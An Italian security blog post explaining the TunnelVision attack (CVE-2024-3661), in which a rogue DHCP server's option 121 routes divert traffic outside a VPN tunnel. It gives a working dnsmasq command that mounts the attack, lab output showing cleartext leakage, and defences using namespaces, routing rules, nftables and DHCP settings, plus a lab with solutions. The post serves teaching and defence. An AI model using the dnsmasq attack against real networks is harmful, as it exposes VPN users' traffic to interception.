---
title: "TunnelVision: quando il DHCP porta il traffico fuori dalla VPN"
description: "Un server DHCP ostile può far uscire il traffico in chiaro mentre la VPN risulta connessa. Come funziona l'option 121 (CVE-2024-3661), perché la rotta più specifica batte il tunnel e come difendersi con policy routing, nftables e network namespace."
slug: "tunnelvision-dhcp-option-121-vpn-leak"
date: 2026-12-28T09:00:00+02:00
lastmod: 2026-12-28T09:00:00+02:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - VPN
    - Attacks
    - Hardening
    - Linux
keywords:
    - TunnelVision
    - CVE-2024-3661
    - DHCP option 121
    - VPN leak
    - WireGuard
    - network namespace
image: "cover.png"
toc: true
math: true
links:
  - title: "RFC 3442 — The Classless Static Route Option for DHCPv4"
    description: "La specifica dell'option 121: formato delle rotte e rapporto con l'opzione Router."
    website: https://datatracker.ietf.org/doc/html/rfc3442
  - title: "Leviathan Security — TunnelVision (CVE-2024-3661)"
    description: "La ricerca originale: tecnica, sistemi coinvolti e contromisure."
    website: https://www.leviathansecurity.com/blog/tunnelvision
  - title: "leviathansecurity/TunnelVision"
    description: "Il repository dei ricercatori, con il materiale per riprodurre l'attacco in laboratorio."
    website: https://github.com/leviathansecurity/TunnelVision
  - title: "WireGuard — Routing & Network Namespace Integration"
    description: "Le soluzioni di instradamento per WireGuard, dalle rotte ai namespace."
    website: https://www.wireguard.com/netns/
---

## Perché conta

Ti colleghi al Wi-Fi di un albergo, accendi la VPN e l'icona diventa verde. Da quel momento la rete
locale dovrebbe vedere solo pacchetti cifrati verso il server VPN. **TunnelVision**, pubblicata a maggio
2024 come CVE-2024-3661, mostra che non è detto: chi controlla il DHCP può far uscire in chiaro il
traffico che vuole, mentre il tunnel resta attivo e l'icona resta verde.

Non viene rotta nessuna cifratura. I pacchetti, semplicemente, nel tunnel non entrano. Il problema
riguarda quindi [WireGuard]({{< relref "post/wireguard-vpn" >}}), OpenVPN e
[IPsec]({{< relref "post/ipsec-vs-wireguard" >}}) allo stesso modo, se è la tabella di routing a
decidere che cosa cifrare. HTTPS continua a proteggere i contenuti, ma chi ascolta vede le destinazioni,
i protocolli e tutto ciò che viaggia senza TLS.

## Come funziona

Una VPN "full tunnel" non sostituisce la rotta di default del Wi-Fi. Di solito ne aggiunge due più
specifiche, `0.0.0.0/1` e `128.0.0.0/1`, che insieme coprono tutto IPv4. Il kernel sceglie infatti la
rotta con il prefisso più lungo tra quelle che contengono la destinazione $d$:

$$r^{*} = \arg\max_{r : d \in r} \text{len}(r)$$

Ma la stessa regola vale per chiunque possa aggiungere rotte, e il DHCP può farlo. L'**option 121**
(RFC 3442) consegna al client un elenco di rotte statiche, ed è una funzione legittima, usata nelle reti
aziendali. Ogni rotta è codificata con la lunghezza del prefisso, i soli byte significativi della
destinazione e il gateway:

$$\text{byte}(p) = 1 + \lceil p/8 \rceil + 4$$

Una `/2` occupa 6 byte. Ne bastano quattro, cioè 24 byte, per coprire tutto IPv4 e battere le due `/1`
della VPN.

```mermaid
sequenceDiagram
    participant C as Client con VPN
    participant D as DHCP ostile e gateway
    participant W as Sito 203.0.113.10
    C->>D: DHCP Request
    D-->>C: ACK + option 121<br/>203.0.113.0/24 via 192.168.50.1
    Note over C: La rotta /24 vince<br/>sulla /1 del tunnel
    C->>D: GET / in chiaro
    D->>W: inoltra (e legge)
    W-->>C: risposta
    Note over C,D: Il tunnel resta attivo
```

L'attaccante può essere il gestore dell'hotspot, oppure un altro client che risponde prima del server
legittimo. Non deve aspettare la prossima connessione: con un lease breve, il client torna presto a
chiedere e può ricevere rotte nuove a VPN già accesa.

## L'attacco

Per l'attaccante è una riga di configurazione. Con `dnsmasq`, da provare solo in un lab tuo o con
autorizzazione:

```bash {hl_lines=[4]}
dnsmasq --conf-file=/dev/null --port=0 --no-daemon \
  --interface=l0 --bind-interfaces \
  --dhcp-range=192.168.50.100,192.168.50.150,2m \
  --dhcp-option=121,0.0.0.0/0,192.168.50.1,203.0.113.0/24,192.168.50.1
```

La prima rotta è quella di default. Serve perché un client che riceve l'option 121 deve ignorare
l'opzione Router: senza, perderebbe la connessione e l'attacco si noterebbe. La seconda è l'esca.

L'ho provato con WireGuard in namespace separati e un web server che risponde con l'indirizzo da cui
viene contattato. Prima e dopo il nuovo lease:

```console
# curl http://203.0.113.10/
ti vedo da 10.8.0.2              # dentro il tunnel
# curl http://203.0.113.10/
ti vedo da 192.168.50.132        # fuori, in chiaro
# ip route get 203.0.113.10
203.0.113.10 via 192.168.50.1 dev c0 src 192.168.50.132 uid 0
```

Nel frattempo l'handshake di WireGuard è recente e `wg show` non segnala nulla. Sul gateway, `tcpdump`
mostra la richiesta HTTP leggibile.

**`wg-quick` non risolve da solo.** Con `AllowedIPs = 0.0.0.0/0` non usa le due `/1`, ma una tabella
dedicata e due regole:

```console {hl_lines=[2]}
0:      from all lookup local
32764:  from all lookup main suppress_prefixlength 0
32765:  not from all fwmark 0xca6c lookup 51820
32766:  from all lookup main
```

La riga evidenziata consulta prima la tabella `main`, ignorando solo la rotta di default, per lasciare
raggiungibile la rete locale. La `/24` arrivata dal DHCP sta proprio in `main`, e vince. Nel lab il
traffico è uscito in chiaro anche così.

## La difesa

**1. Un namespace per le applicazioni.** È la soluzione più solida su Linux. L'interfaccia WireGuard
nasce nel namespace fisico, dove resta il suo socket UDP, e poi viene spostata in un altro. Lì dentro il
Wi-Fi non esiste, e nemmeno le rotte del DHCP:

```bash {hl_lines=[2]}
ip netns add vpn
ip link set wg0 netns vpn            # wg0 già configurata con chiavi e peer
ip -n vpn addr add 10.8.0.2/24 dev wg0
ip -n vpn link set lo up
ip -n vpn link set wg0 up
ip -n vpn route add default dev wg0
ip netns exec vpn curl http://203.0.113.10/     # ti vedo da 10.8.0.2
```

È protetto solo ciò che viene avviato nel namespace: lo stesso `curl` lanciato fuori esce in chiaro.
Ricorda anche il DNS, con un `/etc/netns/vpn/resolv.conf` che punti a un resolver raggiungibile nel
tunnel.

**2. Non consultare `main`.** Se non ti serve la rete locale, togli la regola che apre il varco:

```ini {hl_lines=[4]}
[Interface]
Address = 10.8.0.2/24
PrivateKey = ...
PostUp = ip rule del table main suppress_prefixlength 0
```

Tutto il traffico non marcato da WireGuard passa ora nella tabella 51820, qualunque cosa ci sia in
`main`. Il prezzo è perdere stampanti e NAS. Riaggiungere la sottorete locale come eccezione riapre in
parte il problema, perché anche quella la sceglie il DHCP: meglio il singolo indirizzo che serve.

**3. Un firewall che conosce una sola uscita.** Le rotte dicono dove andare, il firewall dice dove è
vietato andare. È il principio del
[kill switch]({{< relref "post/opensase-kill-switch" >}}), purché le regole guardino l'interfaccia e non
soltanto se il tunnel è acceso:

```nft {hl_lines=[5,8]}
table inet vpnguard {
    chain output {
        type filter hook output priority filter; policy drop;
        oifname "lo" accept
        oifname "wg0" accept
        ip daddr 198.51.100.1 udp dport 51820 accept    # il server VPN
        udp sport 68 udp dport 67 accept                # DHCP
        counter reject
    }
}
```

La fuga diventa un blocco: il `curl` fallisce e il contatore sale. Resta un effetto collaterale segnalato
dai ricercatori. L'attaccante può deviare un indirizzo alla volta e osservare se il traffico cifrato
diminuisce, deducendo con chi stai parlando. Per questo il firewall è un'ottima seconda linea, ma il
namespace rimane preferibile.

**4. Rifiutare le rotte del DHCP.** Con systemd-networkd:

```ini {hl_lines=[2]}
[DHCPv4]
UseRoutes=false
UseGateway=true
```

La seconda riga serve perché `UseGateway` segue il valore di `UseRoutes`, e senza gateway non si naviga.
Con NetworkManager l'impostazione equivalente è `ipv4.ignore-auto-routes yes`. Le reti che dipendono
davvero dall'option 121 smetteranno di funzionare.

Attenzione alla differenza tra *rifiutare* e *non chiedere*. Con `dhclient` ho tolto l'option 121 dalla
lista `request`: un server normale non l'ha più inviata, ma con `--dhcp-option-force` è arrivata lo
stesso e la rotta è stata installata.

Sulle reti che gestisci tu, il [DHCP snooping]({{< relref "post/dhcp-snooping-dynamic-arp-inspection" >}})
blocca i server abusivi. Non aiuta chi si collega a una rete il cui proprietario è l'attaccante.

## Lab

Servono due namespace e nessuna VPN vera: per vedere quale rotta vince basta un'interfaccia finta
chiamata `wg0`. Da root, in una macchina virtuale:

```bash
ip netns add client; ip netns add lan
ip link add c0 netns client type veth peer name l0 netns lan
ip link add wg0 netns client type veth peer name wg0p netns client
ip -n lan addr add 192.168.50.1/24 dev l0; ip -n lan link set l0 up
ip -n client addr add 192.168.50.100/24 dev c0
ip -n client addr add 10.8.0.2/24 dev wg0
for i in c0 wg0 wg0p; do ip -n client link set $i up; done
ip -n client route add default via 192.168.50.1
ip -n client route add 0.0.0.0/1 dev wg0
ip -n client route add 128.0.0.0/1 dev wg0
ip -n client route get 203.0.113.10          # dev wg0
```

1. Aggiungi a mano la rotta che arriverebbe dal DHCP, `203.0.113.0/24 via 192.168.50.1`. Che cosa dice
   ora `ip route get`?
2. Togli la `/24`. Quali rotte deviano *tutto* il traffico, senza conoscere le destinazioni? Quanti byte
   occupano nell'option 121, compresa la rotta di default?
3. Lascia le rotte dell'attaccante e crea la tabella 51820 con una default su `wg0`. Quale regola riporta
   il traffico nel tunnel?

{{< rawhtml >}}
<details><summary>Soluzione</summary>
<ol>
<li><code>via 192.168.50.1 dev c0</code>: la /24 è più lunga della /1.</li>
<li>Le quattro /2: <code>0.0.0.0/2</code>, <code>64.0.0.0/2</code>, <code>128.0.0.0/2</code> e
<code>192.0.0.0/2</code>, tutte via <code>192.168.50.1</code>. Sono 4 × 6 byte, più 5 per la default (che
non ha byte di destinazione): 29 in tutto.</li>
<li><code>ip -n client route add default dev wg0 table 51820</code>, poi
<code>ip -n client rule add not fwmark 51820 table 51820</code>. La nuova regola precede
<code>main</code>, quindi le rotte del DHCP non vengono più consultate. Con una VPN vera bisogna anche
marcare i pacchetti cifrati (<code>wg set wg0 fwmark 51820</code>), altrimenti il tunnel cercherebbe di
passare dentro sé stesso.</li>
</ol>
Per pulire: <code>ip netns del client; ip netns del lan</code>.
</details>
{{< /rawhtml >}}

Per controllare una rete sospetta, guarda le rotte ricevute: `ip route show dev <interfaccia>` deve
mostrare la rete locale, la default e poco altro. Sul cavo,
`tcpdump -nvi <interfaccia> udp port 67 or udp port 68` decodifica l'option 121 come
`Classless-Static-Route`.

## Conclusione

TunnelVision usa una funzione prevista dallo standard: il DHCP può scrivere nella tabella di routing, e
molte VPN si affidano proprio a quella tabella. "Connesso" significa che il tunnel esiste, non che il
traffico ci passi. Per un portatile che viaggia, un firewall legato all'interfaccia è il minimo; dove si
può, un namespace elimina il problema alla radice. La verifica più semplice resta `ip route get` verso un
indirizzo pubblico: se non risponde con l'interfaccia della VPN, qualcuno ha scelto un'altra strada.

**Prossimo nella serie:** [Torna alla roadmap]({{< relref "post/network-security-roadmap" >}})
